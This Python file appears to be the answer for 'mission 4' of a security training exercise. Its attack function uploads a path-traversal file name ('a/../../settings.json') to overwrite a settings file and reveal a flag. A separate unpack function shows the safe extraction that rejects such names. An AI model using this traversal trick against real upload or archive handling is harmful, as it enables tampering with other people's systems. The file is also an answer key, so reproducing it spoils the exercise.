"""One answer for mission 4."""
import io
import pathlib
import zipfile

from missions.common import Refused, find_flag


def attack(target):
    # The filter looks at the start of the name. The way up comes later.
    target.upload({"a/../../settings.json": '{"show_key": true}'})
    return find_flag(target.status())


def unpack(data, folder):
    """Work out the real place of every file before writing any."""
    folder = pathlib.Path(folder).resolve()
    with zipfile.ZipFile(io.BytesIO(data)) as archive:
        places = {}
        for name in archive.namelist():
            place = (folder / name).resolve()
            if place == folder or not place.is_relative_to(folder):
                raise Refused("outside the folder")
            places[name] = place
        for name, place in places.items():
            if name.endswith("/"):
                place.mkdir(parents=True, exist_ok=True)
                continue
            place.parent.mkdir(parents=True, exist_ok=True)
            place.write_bytes(archive.read(name))
